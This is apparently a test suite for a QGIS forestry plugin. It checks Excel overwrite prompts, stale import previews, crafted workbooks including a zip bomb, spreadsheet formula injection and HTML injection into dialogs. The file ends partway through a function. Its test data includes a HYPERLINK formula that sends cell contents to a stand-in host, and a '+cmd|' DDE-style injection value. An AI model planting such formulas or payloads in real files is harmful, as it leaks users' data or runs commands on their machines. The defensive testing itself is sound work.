"""Excel in and out, change logs, coordinate / CNBD / lot-number dialogs: findings 5, 18, 23–27, 47, 52, 56, 57
(and 29, 59: the message says where the log is). All data is made up."""
import csv
import os
import time
import zipfile

import _head as H
from qgis.core import (QgsCoordinateReferenceSystem, QgsCoordinateTransformContext, QgsField, QgsProject,
                       QgsVectorFileWriter, QgsVectorLayer)
from qgis.PyQt.QtCore import Qt, QTimer
from qgis.PyQt.QtGui import QImage
from qgis.PyQt.QtWidgets import QApplication, QDialog, QLabel, QMessageBox, QTextBrowser, QToolBar
from tindong import i18n as I18N
from tindong import settings as S
from tindong.compat import T_DATE
from tindong.core import cnbd_stt as C
from tindong.core import lotnum as LN
from tindong.core import safe as SAFE
from tindong.core import xlsxr as XR
from tindong.core import xlsxw as X
from tindong.i18n import qtx
from tindong.ui import cnbd_stt_dialog as CD
from tindong.ui import coordupd_dialog as CU
from tindong.ui import dlg490 as D
from tindong.ui import lotnum_dialog as LD
from tindong.ui import sel_info as SI
from tindong.ui import table_excel as TE
from tindong.ui import table_import as TI
from tindong.ui import table_pivot as TP

I18N.set_lang("vi")
S.data_root = lambda sub: os.path.join(H.W, "data", "TinDong_" + sub)
IFACE = H.Iface()
YES, NO = QMessageBox.StandardButton.Yes, QMessageBox.StandardButton.No

# a picture 1200 × 900: a text that Qt draws as HTML with <img src=…> in it becomes that large
BIG = os.path.join(H.W, "x.png")
_im = QImage(1200, 900, QImage.Format.Format_RGB32)
_im.fill(0xFF0000)
_im.save(BIG)
TAG = f"<img src='{BIG}'>"

ASK = {"n": 0, "answer": NO, "text": ""}        # answers and texts of the message boxes
BOX = []
SAVE = {"path": ""}                             # what the save dialog gives back


def _question(_p, _t, text, *_a, **_k):
    ASK["n"] += 1
    ASK["text"] = text
    return ASK["answer"]


def _box(_p, _t, text, *_a, **_k):
    BOX.append(text)
    return QMessageBox.StandardButton.Ok


qtx.QMessageBox.question = staticmethod(_question)
qtx.QMessageBox.warning = qtx.QMessageBox.information = staticmethod(_box)
qtx.QFileDialog.getSaveFileName = staticmethod(lambda *_a, **_k: (SAVE["path"], ""))


def asked(answer=NO):
    ASK.update(n=0, answer=answer, text="")


def draws(x) -> bool:
    """The widget (or a label / tooltip / message box holding this text) shows the picture of TAG."""
    w = x if isinstance(x, QLabel) else QLabel(x)
    return w.sizeHint().height() >= 900


def bar_draws() -> bool:
    it = IFACE.mb.currentItem()
    tb = it.findChildren(QTextBrowser)[0] if it is not None else None
    return tb is None or "\ufffc" in tb.toPlainText()


def bar_text() -> str:
    return IFACE.mb.currentItem().findChildren(QTextBrowser)[0].toPlainText()


def put(path, text):
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)


def get(path) -> bytes:
    with open(path, "rb") as fh:
        return fh.read()


# ------------------------------------------------------------------------------------------- 47, 24: overwriting
def t47_options_dialog():
    lyr = H.layer(["fid_lo:string(10)", "loai:string(20)"], [["1", "Keo"], ["2", "Bạch đàn"]], "Lo47")
    p = os.path.join(H.W, "sua_tay.xlsx")
    put(p, "bản người dùng đã sửa")
    d = TE.ExcelExportDialog(lyr)
    d.cols.item(0).setCheckState(Qt.CheckState.Unchecked)
    asked(NO)
    d.path.setText(p)
    d.go.click()
    H.check("47 existing file: asked once", ASK["n"] == 1, ASK)
    H.check("47 the question names the file", "sua_tay.xlsx" in ASK["text"], ASK["text"])
    H.check("47 No: the dialog is not accepted, choices kept",
            d.result() != int(getattr(QDialog.DialogCode.Accepted, "value", QDialog.DialogCode.Accepted))
            and d.path.text() == p and d.cols.item(0).checkState() == Qt.CheckState.Unchecked)
    asked(NO)
    d.path.setText(p[:-5])                       # the plugin adds .xlsx: same file
    d.go.click()
    H.check("47 name without .xlsx: asked about the real file", ASK["n"] == 1 and d.result() == 0, (ASK, d.result()))
    asked(YES)
    d.go.click()
    H.check("47 Yes: accepted", ASK["n"] == 1 and d.result() == 1, (ASK, d.result()))
    d = TE.ExcelExportDialog(lyr)
    asked(NO)
    SAVE["path"] = p
    d._browse()
    d.go.click()
    H.check("47 path just confirmed in the save dialog: no second question", ASK["n"] == 0 and d.result() == 1, ASK)
    d = TE.ExcelExportDialog(lyr)
    asked(NO)
    d._browse()
    q = os.path.join(H.W, "khac.xlsx")
    put(q, "tệp khác")
    d.path.setText(q)
    d.go.click()
    H.check("47 path edited after the save dialog: asked", ASK["n"] == 1 and d.result() == 0, ASK)
    d = TE.ExcelExportDialog(lyr)
    asked(NO)
    SAVE["path"] = q[:-5]                        # the save dialog did not see khac.xlsx
    d._browse()
    d.go.click()
    H.check("47/24 “…” with a name without .xlsx: asked", ASK["n"] == 1 and d.result() == 0, ASK)
    d = TE.ExcelExportDialog(lyr)
    asked(NO)
    d.path.setText(os.path.join(H.W, "chua_co.xlsx"))
    d.go.click()
    H.check("47 new file: no question", ASK["n"] == 0 and d.result() == 1, ASK)


def t47_button():
    """The whole way: ▾ Tùy chọn xuất Excel… → Xuất Excel."""
    lyr = H.layer(["loai:string(20)"], [["Keo"]], "Lo47b")
    b = TE.ExcelButton(None, QToolBar(), lyr, None, IFACE.mw)
    p = os.path.join(H.W, "ban_sua.xlsx")
    put(p, "bản người dùng đã sửa")
    S.save_excel_options(open=False)
    seen = []

    def press():
        d = next((w for w in QApplication.topLevelWidgets() if isinstance(w, TE.ExcelExportDialog) and w.isVisible()),
                 None)
        if d is None:
            return QTimer.singleShot(50, press)
        d.open_after.setChecked(False)
        d.path.setText(p)
        d.go.click()
        seen.append(d.isVisible())
        if d.isVisible():
            d.reject()

    asked(NO)
    QTimer.singleShot(50, press)
    b.options()
    H.check("47 No: the edited workbook is still there", get(p) == "bản người dùng đã sửa".encode(), get(p)[:20])
    H.check("47 No: back in the dialog", seen == [True], seen)
    asked(YES)
    QTimer.singleShot(50, press)
    out = b.options()
    H.check("47 Yes: written", out == p and XR.read_table(p)[1][0] == "Keo", out)


def t24_suffix():
    lyr = H.layer(["xa:string(20)", "nam:integer"], [["Xã A", 2020], ["Xã B", 2021]], "Lo24")
    p = os.path.join(H.W, "baocao.xlsx")
    pv = TP.PivotDialog(None, lyr)
    pv.open_after.setChecked(False)
    pv.k[0].setCurrentIndex(pv.k[0].findData("xa"))
    pv.run()
    btn = TE.ExcelButton(None, QToolBar(), lyr, None, IFACE.mw)
    S.save_excel_options(open=False)
    ways = (("dlg490.save_xlsx", lambda: D.save_xlsx(None, "a.xlsx", ["Cột"], [["x"]], "Bảng")),
            ("table_pivot.export", pv.export), ("Xuất Excel (quick)", lambda: btn.quick("all")))
    for name, fn in ways:
        put(p, "cũ")
        SAVE["path"] = p[:-5]
        asked(NO)
        fn()
        H.check(f"24 {name}: No keeps the file", ASK["n"] == 1 and get(p) == "cũ".encode(), (ASK, get(p)[:10]))
        asked(YES)
        fn()
        H.check(f"24 {name}: Yes writes it", ASK["n"] == 1 and len(XR.read_table(p)) >= 2, ASK)
        put(p, "cũ")
        SAVE["path"] = p
        asked(NO)
        fn()
        H.check(f"24 {name}: asked by the save dialog already", ASK["n"] == 0 and len(XR.read_table(p)) >= 2, ASK)
        os.remove(p)
        SAVE["path"] = p[:-5]
        fn()
        H.check(f"24 {name}: new file, no question", ASK["n"] == 0 and len(XR.read_table(p)) >= 2, ASK)


# ------------------------------------------------------------------------------------------- 23: stale import plan
def gpkg(name, rows):
    """A GeoPackage layer (memory layers cannot be saved to)."""
    src = H.layer(["malo:string(10)", "loai:string(20)", "nam:integer"], rows, name, add=False)
    p = os.path.join(H.W, name + ".gpkg")
    o = QgsVectorFileWriter.SaveVectorOptions()
    o.driverName = "GPKG"
    QgsVectorFileWriter.writeAsVectorFormatV3(src, p, QgsCoordinateTransformContext(), o)
    lyr = QgsVectorLayer(p, name, "ogr")
    QgsProject.instance().addMapLayer(lyr)
    return lyr, p


def importer(lyr, rows, commit=False):
    p = os.path.join(H.W, f"nhap_{lyr.name()}.xlsx")
    X.write(p, [X.Sheet("Lô", [X.Col("malo", "s"), X.Col("loai", "s"), X.Col("nam", "i")], rows)])
    d = TI.ImportDialog(None, lyr, None, p)
    d.log.setChecked(False)
    d.commit.setChecked(commit)
    d.preview()
    return d


def val(lyr, k, name):
    return next(f[name] for f in lyr.getFeatures() if f["malo"] == k)


def t23_import():
    lyr, p = gpkg("Lo23", [["A1", "Keo", 2020], ["A2", "Keo", 2021], ["A3", "Keo", 2022]])
    fid = {f["malo"]: f.id() for f in lyr.getFeatures()}
    i_loai, i_nam = lyr.fields().indexOf("loai"), lyr.fields().indexOf("nam")
    new = [["A1", "Bạch đàn", 2020], ["A2", "Mỡ", 2021], ["A3", "Keo", 2022]]
    d = importer(lyr, new)
    H.check("23 plan: 2 cells", sorted(d.plan.changes) == sorted([fid["A1"], fid["A2"]]), d.plan.changes)
    lyr.startEditing()
    lyr.changeAttributeValue(fid["A1"], i_loai, "Quế")          # corrected by hand after the preview
    BOX.clear()
    d.apply()
    H.check("23 changed since the preview: nothing written", val(lyr, "A1", "loai") == "Quế"
            and val(lyr, "A2", "loai") == "Keo", (val(lyr, "A1", "loai"), val(lyr, "A2", "loai")))
    H.check("23 a message asks for a new preview", len(BOX) == 1 and "Xem trước" in BOX[0], BOX)
    H.check("23 the write button waits for it", not d.b_apply.isEnabled())
    d.preview()
    d.apply()
    H.check("23 after a new preview it writes", val(lyr, "A1", "loai") == "Bạch đàn" and val(lyr, "A2", "loai") == "Mỡ")
    lyr.rollBack()
    # key of a lot changed: the row belongs to another lot now
    d = importer(lyr, new)
    lyr.startEditing()
    lyr.changeAttributeValue(fid["A1"], lyr.fields().indexOf("malo"), "B9")
    d.apply()
    H.check("23 lot code changed since the preview: not written", next(f["loai"] for f in lyr.getFeatures()
            if f.id() == fid["A1"]) == "Keo")
    lyr.rollBack()
    # a lot deleted since the preview
    d = importer(lyr, new)
    lyr.startEditing()
    lyr.deleteFeature(fid["A2"])
    d.apply()
    H.check("23 lot deleted since the preview: not written", val(lyr, "A1", "loai") == "Keo")
    lyr.rollBack()
    # a change elsewhere in the layer does not matter for the plan, but must not be saved along
    d = importer(lyr, new, commit=True)
    H.check("23 save box usable while nothing else is pending", d.commit.isEnabled() and d.commit.isChecked())
    lyr.startEditing()
    lyr.changeAttributeValue(fid["A3"], i_nam, 1999)
    H.pump()
    H.check("23 save box off while other edits are unsaved", not d.commit.isEnabled() and not d.commit.isChecked())
    d.apply()
    H.check("23 plan written, other edits still unsaved", val(lyr, "A1", "loai") == "Bạch đàn" and lyr.isModified())
    disk = QgsVectorLayer(p, "disk", "ogr")
    H.check("23 nothing saved to the file", {f["nam"] for f in disk.getFeatures()} == {2020, 2021, 2022}
            and val(disk, "A1", "loai") == "Keo")
    del disk
    lyr.rollBack()
    H.pump()
    H.check("23 save box back with the user's choice", d.commit.isEnabled() and d.commit.isChecked())
    # nothing else pending: the box saves as before
    d = importer(lyr, new, commit=True)
    d.apply()
    disk = QgsVectorLayer(p, "disk", "ogr")
    H.check("23 save box: saved when only the import is pending", val(disk, "A1", "loai") == "Bạch đàn"
            and not lyr.isModified(), d.summary.text())
    del disk
    # another layer of the same file with unsaved edits
    two = QgsVectorLayer(p, "Lo23 (2)", "ogr")
    QgsProject.instance().addMapLayer(two)
    d = importer(lyr, [["A1", "Quế", 2020]], commit=True)
    two.startEditing()
    two.changeAttributeValue(fid["A2"], i_nam, 1990)
    d.apply()
    H.check("23 same file edited in another layer: written, not saved", val(lyr, "A1", "loai") == "Quế"
            and lyr.isModified(), d.summary.text())
    two.rollBack()
    lyr.rollBack()
    QgsProject.instance().removeMapLayer(two.id())


def t23_options():
    """The write button belongs to the preview shown: other settings, another file or layer need a new preview."""
    lyr = H.layer(["malo:string(10)", "loai:string(20)", "nam:integer"], [["A1", "Keo", 2020]], "Lo23o")
    H.layer(["malo:string(10)", "loai:string(20)", "nam:integer"], [["A1", "Keo", 2020]], "Lo23p")
    acts = (("empty cells", lambda: d.clear_empty.setChecked(not d.clear_empty.isChecked())),
            ("column mapping", lambda: d.map_tbl.cellWidget(2, 1).setCurrentIndex(0)),
            ("key field", lambda: d.key_fld.setCurrentIndex(0)),
            ("header row beyond the file, then another layer",
             lambda: (d.hdr.setValue(40), d.layer_cb.setCurrentIndex(d.layer_cb.findText("Lo23p")))),
            ("another file that cannot be read", lambda: d._open(os.path.join(H.W, "khong_co.xlsx"))))
    for name, fn in acts:
        d = importer(lyr, [["A1", "Mỡ", 2021]])
        ok = d.b_apply.isEnabled()
        fn()
        H.check(f"23 {name} changed: preview stale", ok and not d.b_apply.isEnabled(), (ok, d.b_apply.isEnabled()))
    # a file or sheet that cannot be read: nothing of the one read before may be previewed or written under its name
    good = importer(lyr, [["A1", "Mỡ", 2021]]).path.text()
    two = os.path.join(H.W, "hai_trang.xlsx")
    with zipfile.ZipFile(good) as a, zipfile.ZipFile(two, "w") as b:
        for n in a.namelist():
            t = a.read(n).decode("utf-8")
            if n == "xl/workbook.xml":
                t = t.replace("</sheets>", '<sheet name="Hỏng" sheetId="99" r:id="rId99"/></sheets>')
            elif n == "xl/_rels/workbook.xml.rels":
                t = t.replace("</Relationships>", '<Relationship Id="rId99" Target="worksheets/hong.xml"/></Relationships>')
            b.writestr(n, t.encode("utf-8"))
        b.writestr("xl/worksheets/hong.xml", f'<worksheet {NS}><sheetData><row r="1048577"/></sheetData></worksheet>')
    d = importer(lyr, [["A1", "Mỡ", 2021]])
    d._open(two)
    d.preview()
    ok = d.b_apply.isEnabled()
    BOX.clear()
    d.sheet.setCurrentIndex(1)
    H.check("23 a sheet that cannot be read: preview stale", ok and len(BOX) == 1 and not d.b_apply.isEnabled(), (ok, BOX))
    for name, fn in (("sheet", lambda: None), ("file", lambda: (d._open(good), d._open(os.path.join(H.W, "khong_co.xlsx"))))):
        fn()
        d.preview()
        d.apply()
        H.check(f"23 a {name} that cannot be read: the rows read before are not used", not d.b_apply.isEnabled()
                and not lyr.isEditable() and val(lyr, "A1", "loai") == "Keo", (d.path.text(), d.summary.text()))
        lyr.rollBack()
    # the path can be typed: neither the preview nor the button may still belong to the file loaded before
    other = os.path.join(H.W, "go_tay.xlsx")
    X.write(other, [X.Sheet("Lô", [X.Col("malo", "s"), X.Col("loai", "s")], [["A1", "Quế"]])])
    d = importer(lyr, [["A1", "Mỡ", 2021]])
    ok = d.b_apply.isEnabled()
    d.path.setText(other)
    H.check("23 path typed after the preview: preview stale", ok and not d.b_apply.isEnabled(), ok)
    d.preview()
    d.apply()
    H.check("23 path typed: that file is the one written", val(lyr, "A1", "loai") == "Quế" and val(lyr, "A1", "nam") == 2020,
            (val(lyr, "A1", "loai"), val(lyr, "A1", "nam")))
    lyr.rollBack()
    # corrected in Excel and saved between two previews: the new values, with the columns matched by hand
    d = importer(lyr, [["A1", "Sai", 2021]])
    p = d.path.text()
    cols = [X.Col("malo", "s"), X.Col("loai", "s"), X.Col("nam", "i")]
    j = d.headers.index("nam")
    d.map_tbl.cellWidget(j, 1).setCurrentIndex(0)            # “(bỏ qua)”
    d.preview()
    X.write(p, [X.Sheet("Lô", cols, [["A1", "Đúng rồi", 2024]])])
    d.preview()
    d.apply()
    H.check("23 workbook saved again: the new values are written, the matched columns stay",
            val(lyr, "A1", "loai") == "Đúng rồi" and val(lyr, "A1", "nam") == 2020, (val(lyr, "A1", "loai"), val(lyr, "A1", "nam")))
    lyr.rollBack()
    lo = [["A1", "Đúng rồi", 2024]]
    X.write(p, [X.Sheet("Khác", cols[:1], [["A1"]]), X.Sheet("Lô", cols, lo)])
    BOX.clear()
    d.preview()
    H.check("23 a sheet put before it: same sheet, matched columns stay, no question", d.sheet.currentText() == "Lô" and
            d.sheet.count() == 2 and len(d.plan.diffs) == 1 and not BOX, (d.sheet.currentText(), d.headers, BOX))
    X.write(p, [X.Sheet("Khác", cols[:1], [["A1"]]), X.Sheet("Lô", [cols[0], cols[2], cols[1]], [["A1", 2025, "Tràm"]])])
    d.preview()
    H.check("23 other columns: the user looks at the matching first", d.headers == ["malo", "nam", "loai"] and d.plan is None and
            not d.b_apply.isEnabled() and len(BOX) == 1, (d.headers, d.plan, BOX))
    d.preview()
    H.check("23 other columns: then previewed", len(d.plan.diffs) == 2 and d.b_apply.isEnabled(), d.plan)
    X.write(p, [X.Sheet("Lô", [cols[0], cols[2], cols[1]], [["A1", 2026, "Tràm"]])])
    BOX.clear()
    d.preview()
    H.check("23 the sheet before it deleted: no error", len(d.plan.diffs) == 2 and not BOX, BOX)
    # the chosen sheet is renamed in Excel: the first one must not be written in its place
    X.write(p, [X.Sheet("Tháng 1", cols, [["A1", "Cũ", 2001]]), X.Sheet("Lô 2", cols, lo)])
    d.preview()
    H.check("23 chosen sheet gone: nothing to write, said", d.plan is None and not d.b_apply.isEnabled() and len(BOX) == 1, BOX)
    BOX.clear()
    d.sheet.setCurrentIndex(1)
    X.write(p, [X.Sheet("Tháng 1", cols, [["A1", "Cũ", 2001]]), X.Sheet("Lô 3", cols, lo)])
    d.sheet.setCurrentIndex(0)
    d.sheet.setCurrentIndex(1)
    H.check("23 sheets picked after a change: rows of the sheet shown", d.sheet.currentText() == "Lô 3" and
            d.rows_all[-1][1] == "Đúng rồi", (d.sheet.currentText(), d.rows_all))
    keep = p + ".giu"
    os.rename(p, keep)
    BOX.clear()
    d.preview()
    H.check("23 workbook away: said, nothing to write", len(BOX) == 1 and not d.b_apply.isEnabled(), BOX)
    os.rename(keep, p)
    d.preview()
    H.check("23 workbook back: previewed again", d.plan is not None and d.b_apply.isEnabled(), BOX)
    # a key the plugin cannot guess, matched by hand: never replaced by “first column = fid” on its own
    key = [X.Col("stt", "i"), X.Col("Mã số", "s"), X.Col("loai", "s")]
    rows = [[5, "A1", "Mỡ"]]
    X.write(p, [X.Sheet("Lô", key, rows)])
    d._open(p)
    d.key_col.setCurrentIndex(d.key_col.findData(1))
    d.key_fld.setCurrentIndex(d.key_fld.findData("malo"))
    d.preview()
    ok = [x[1] for x in d.plan.diffs]
    X.write(p, [X.Sheet("Lô", key, rows), X.Sheet("Ghi chú", key[:1], [[1]])])
    d.preview()
    H.check("23 key matched by hand stays when a sheet is added", ok == ["A1"] and [x[1] for x in d.plan.diffs] == ["A1"], (ok, d.plan))
    X.write(p, [X.Sheet("Lô", key + [X.Col("", "s")], [r + [""] for r in rows])])
    BOX.clear()
    d.preview()
    H.check("23 an empty cell after the header: key and columns stay", [x[1] for x in d.plan.diffs] == ["A1"] and not BOX, (d.plan, BOX))
    X.write(p, [X.Sheet("Bìa", [], []), X.Sheet("Lô mới", key, rows)])
    d.preview()
    H.check("23 chosen sheet gone, the first one is empty: said", d.plan is None and not d.b_apply.isEnabled() and len(BOX) == 1, BOX)
    d.hdr.setValue(9)
    d.preview()
    d.sheet.setCurrentIndex(1)
    d.hdr.setValue(9)
    d.preview()
    H.check("23 header row after the last row: nothing to preview, said", d.plan is None and not d.b_apply.isEnabled() and
            d.summary.text().startswith("0 dòng"), (d.plan, d.summary.text()))
    # the path emptied, another sheet picked, the same path put back: the rows are those of the sheet shown
    X.write(p, [X.Sheet("A", cols, [["A1", "tờ A", 2001]]), X.Sheet("B", cols, [["A1", "tờ B", 2002]])])
    d._open(p)
    d.preview()
    d.path.setText("")
    d.preview()
    H.check("23 path emptied: nothing to write", d.plan is None and not d.b_apply.isEnabled(), d.plan)
    d.path.setText(p)
    d.preview()
    d.path.setText("")
    d.sheet.setCurrentIndex(1)
    d.path.setText(p)
    d.preview()
    H.check("23 path emptied and put back: rows of the sheet shown", d.plan is not None and
            f"tờ {d.sheet.currentText()}" in [x[5] for x in d.plan.diffs], (d.sheet.currentText(), d.plan))
    X.write(other, [X.Sheet("Lô", key, rows)])
    d.path.setText(other)
    d.preview()
    H.check("23 path typed, key not known: no preview yet", d.plan is None and not d.b_apply.isEnabled(), d.plan)


# ------------------------------------------------------------------------------------------- 5: crafted workbooks
NS = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"'


def book(name, sheet, shared=None):
    p = os.path.join(H.W, name)
    r = "http://schemas.openxmlformats.org"
    with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("xl/workbook.xml", f'<workbook {NS} xmlns:r="{r}/officeDocument/2006/relationships"><sheets>'
                                      '<sheet name="A" sheetId="1" r:id="rId1"/></sheets></workbook>')
        z.writestr("xl/_rels/workbook.xml.rels", f'<Relationships xmlns="{r}/package/2006/relationships">'
                                                 '<Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>')
        if shared is not None:
            z.writestr("xl/sharedStrings.xml", shared)
        z.writestr("xl/worksheets/sheet1.xml", f"<worksheet {NS}><sheetData>{sheet}</sheetData></worksheet>")
    return p


def refused(p):
    try:
        wb = XR.Workbook(p)
        try:
            for _r in wb.rows(0):
                pass
        finally:
            wb.close()
    except ValueError as e:
        return str(e)
    return ""


def t5_reader():
    row = '<row r="1"><c r="A1"><v>1</v></c><c r="%s1"><v>2</v></c></row>'
    r = XR.read_table(book("cot.xlsx", row % "ZZZZZ"))
    ok = H.check("5 column ZZZZZ ignored", r == [[1]], len(r[0]))
    if ok:                                               # would need gigabytes in the unfixed reader
        t = time.time()
        H.check("5 column ZZZZZZZ ignored", XR.read_table(book("cot7.xlsx", row % "ZZZZZZZ")) == [[1]])
        H.check("5 100,000 letters ignored, at once", XR.read_table(book("cotn.xlsx", row % ("Z" * 100000))) == [[1]]
                and time.time() - t < 2, time.time() - t)
    r = XR.read_table(book("xfd.xlsx", row % "XFD"))
    H.check("5 last Excel column XFD is read", len(r[0]) == 16384 and r[0][-1] == 2, len(r[0]))
    H.check("5 row 1,048,576 is read", XR.read_table(book("dong.xlsx", '<row r="1048576"><c r="A1048576"><v>5</v></c></row>'))
            == [[5]])
    e = refused(book("dong2.xlsx", '<row r="1048577"><c r="A1048577"><v>5</v></c></row>'))
    H.check("5 row 1,048,577: clear message", "Excel" in e, e)
    e = refused(book("dong3.xlsx", '<row r="%s"><c><v>5</v></c></row>' % ("9" * 5000)))
    H.check("5 row number of 5,000 digits: clear message", "Excel" in e, e)
    e = refused(book("rong.xlsx", "".join(f'<row r="{i}"><c r="XFD{i}"><v>1</v></c></row>' for i in range(1, 4200))))
    H.check("5 thousands of rows out to XFD: stops", "Excel" in e, e)
    bomb = f"<sst {NS}><si><t>a</t></si>" + " " * (40 << 20) + "</sst>"
    p = book("bom.xlsx", row % "B", bomb)
    e = refused(p)
    H.check(f"5 zip bomb ({os.path.getsize(p) // 1024} KB → 40 MB of text): stops", "Excel" in e, e)
    # tags alone fill the memory (about 80 bytes each) although the size and the ratio look ordinary; small limit here
    real, XR.MAX_HELD = getattr(XR, "MAX_HELD", 0), 10_000
    e = refused(book("the.xlsx", row % "B", f"<sst {NS}>" + "<si/>" * 20_000 + "</sst>"))
    H.check("5 shared strings of nothing but tags: stops", "Excel" in e, e)
    e = refused(book("the2.xlsx", '<row r="1"><c r="A1"><v>1</v></c>' + "<c/>" * 20_000 + "</row>"))
    H.check("5 a row of nothing but tags: stops", "Excel" in e, e)
    # ordinary workbooks as before (more tags than that limit, which counts per row)
    rows = [[i, f"Lô {i}", i * 0.5, None, "x"] for i in range(3000)]
    p = os.path.join(H.W, "thuong.xlsx")
    X.write(p, [X.Sheet("A", [X.Col("fid", "i"), X.Col("lo", "s"), X.Col("dt", "f", 2), X.Col("trong", "s"),
                          X.Col("gc", "s")], rows)])
    r = XR.read_table(p)
    H.check("5 ordinary workbook unchanged", len(r) == 3001 and r[1:] == rows, r[:3])
    XR.MAX_HELD = real


def t5_dialog():
    lyr = H.layer(["malo:string(10)"], [["A1"]], "Lo5")
    BOX.clear()
    TI.ImportDialog(None, lyr, None, book("dong4.xlsx", '<row r="9999999"><c r="A1"><v>5</v></c></row>'))
    H.check("5 the import dialog shows the reason", len(BOX) == 1 and "giới hạn của Excel" in BOX[0], BOX)


# ------------------------------------------------------------------------------------------- 25, 26, 57: formulas
EVIL = '=HYPERLINK("http://x.example/?"&A2,"xem")'


def is_formula(s: str) -> bool:
    return SAFE.cell(s) != s


def t25_clipboard():
    lyr = H.layer(["loai:string(60)", "so:integer"], [["=1+1", 1], ["+cmd|x", 2], ["Keo\n=2+2\t=3+3", 3], ["-A", 4],
                                                      ["Bạch đàn", 5]], "Lớp\n=4+4\t=5+5")
    lyr.setFieldAlias(0, EVIL)
    lyr.selectAll()
    opts = {"si_sum_by": "auto", "si_alias": True}
    acc = SI.SumAcc(lyr, lyr.selectedFeatureIds(), None, opts)
    acc.fixed, acc.cands = "loai", []
    from tindong.core import thematic as TH
    from tindong.ui import thematic as TM
    acc.idx = {"loai": 0}
    acc.stats = {"loai": TH.Stats("loai", "", False, TM.decoder(lyr, "loai", None), "polygon")}
    while not acc.step(100):
        pass
    t = SI.table_tsv(acc.result(), opts)
    cells = [c for ln in t.split("\n") for c in ln.split("\t")]
    H.check("25 no cell of the copied summary is a formula", not [c for c in cells if is_formula(c)],
            [c for c in cells if is_formula(c)])
    H.check("25 the values are there", any("1+1" in c for c in cells) and "Bạch đàn" in cells, cells)
    H.check("25 one row per group", sum(1 for ln in t.split("\n") if ln.count("\t") == 3) == 6, t)


def rows_of(p):
    with open(p, encoding="utf-8-sig", newline="") as fh:
        return list(csv.reader(fh))


def t26_57_logs():
    lyr = H.layer(["=1+1:string(60)", "so:double"], [[EVIL, -1.5], ["-3,5", 2]], "=2+2")
    p = CU.write_log_cells(lyr, "coord", {1: {"=1+1": "@x", "so": -2.5}, 2: {"=1+1": "7"}},
                           {1: {"=1+1": EVIL, "so": -1.5}, 2: {"=1+1": "-3,5"}}, False)
    r = rows_of(p)
    H.check("26 coordinate log: no formula", not [c for ln in r for c in ln if is_formula(c)], r)
    H.check("26 numbers stay numbers", r[2][2:4] == ["-1.5", "-2.5"] and r[3][2:4] == ["-3,5", "7"], r)
    H.check("26 the old value can be read in the log", r[1][2] == "'" + EVIL, r[1])
    p = CD.write_log(lyr, "cnbd", "=1+1", [(1, "+A", EVIL), (2, None, 12)], True)
    r = rows_of(p)
    H.check("57 CNBD log: no formula", not [c for ln in r for c in ln if is_formula(c)], r)
    H.check("57 numbers and blanks unchanged", r[2][2:4] == ["12", ""], r)


def t57_lot_table():
    lyr = H.layer(["k:string(20)", "lo:string(40)"], [["=K1", "=9+9"], ["=K1", ""], ["2", "5"]], "Lo57")
    d = LD.LotNumDialog(IFACE, lyr)
    d.c_code.setCurrentIndex(d.c_code.findData("lo"))
    d.c_g[0].setCurrentIndex(d.c_g[0].findData("k"))
    d.cb_map.setChecked(False)
    d.preview()
    p = d.save_csv(os.path.join(H.W, "bang.csv"))
    r = rows_of(p)
    H.check("57 lot table: no formula", not [c for ln in r for c in ln if is_formula(c)], r)
    # “Nhập từ Excel” reads .csv: the plugin's own table comes back with the real values
    back = XR.read_table(p)
    want = [[str(q.fid), "/".join(q.group) or None, q.old or None, q.new or None] for q in d.plan.rows]
    H.check("57 read back by the import: original values", [x[:4] for x in back[1:]] == want, (back, want))
    put(p, "a,b\n'chữ,'5\n'=1+1,x'\n")
    H.check("57 other apostrophes are kept", XR.read_table(p)[1] == ["'chữ", "'5"], XR.read_table(p))
    d.reject()


# ------------------------------------------------------------------------------------------- 27, 56: data as HTML
PRJ = ('PROJCS["%s",GEOGCS["GCS_WGS_1984",DATUM["D_WGS_1984",SPHEROID["WGS_1984",6378137.0,298.257223563]],'
       'PRIMEM["Greenwich",0.0],UNIT["Degree",0.0174532925199433]],PROJECTION["Transverse_Mercator"],'
       'PARAMETER["False_Easting",500000.0],PARAMETER["False_Northing",0.0],PARAMETER["Central_Meridian",105.75],'
       'PARAMETER["Scale_Factor",0.9999],PARAMETER["Latitude_Of_Origin",0.0],UNIT["Meter",1.0]]')


def t27_coord():
    lyr = H.layer([f"X{TAG}:double", f"Y{TAG}:double"], [[2330045, 431075], [2330045, 431275]], "Lo27")
    crs = QgsCoordinateReferenceSystem.fromWkt(PRJ % TAG)
    H.check("27 (the crafted .prj gives this description)", TAG in crs.description(), crs.description())
    lyr.setCrs(crs)
    H.check("27 (the probe sees a picture)", draws("Hệ " + crs.description()) and not draws("Hệ tọa độ"))
    d = CU.CoordDialog(IFACE, lyr)
    H.check("27 CRS description is shown as text", TAG in d.src_lbl.text() and not draws(d.src_lbl), d.src_lbl.text())
    CD.fill_combo(d.c_x, lyr.fields().names(), f"Y{TAG}")
    CD.fill_combo(d.c_y, lyr.fields().names(), f"X{TAG}")
    d._axis_check()
    H.check("27 axis note", TAG in d.axis_note.text() and not draws(d.axis_note), d.axis_note.text())
    d.c_lon.setEditText("LON" + TAG)
    d.c_lat.setEditText("LAT_A&B")
    d.preview()
    H.check("27 statistics with new field names", "tạo trường mới" in d.stats.text() and not draws(d.stats),
            d.stats.text())
    d.c_lat.setEditText("LON" + TAG)
    d.c_lon.setEditText("LON" + TAG)
    lyr.addExpressionField("to_date('2020-01-01')", QgsField("NGAY" + TAG, T_DATE))
    d.c_lon.setEditText("NGAY" + TAG)
    d.preview()
    H.check("27 a refusal that names a field", "không phải số" in d.stats.text() and not draws(d.stats), d.stats.text())
    d.reject()


def t27_write_error():
    """A message box with a value of the data in it."""
    lyr = H.layer(["src:string(200)", "dst:integer"], [["Lô " + TAG, None], ["2", None]], "Lo27e")
    d = CD.CnbdDialog(IFACE, lyr)
    CD.fill_combo(d.c_src, lyr.fields().names(), "src")
    CD.fill_combo(d.c_dst, lyr.fields().names(), "dst")
    d.preview()
    BOX.clear()
    d.accept()
    H.check("27 box “… ô không ghi được”", len(BOX) == 1 and "không ghi được" in BOX[0] and not draws(BOX[0]), BOX)
    d.reject()


def t27_import():
    lyr = H.layer(["malo:string(10)", f"n{TAG}:integer"], [["A1", 1]], "Lo27i")
    p = os.path.join(H.W, "nhap27.xlsx")
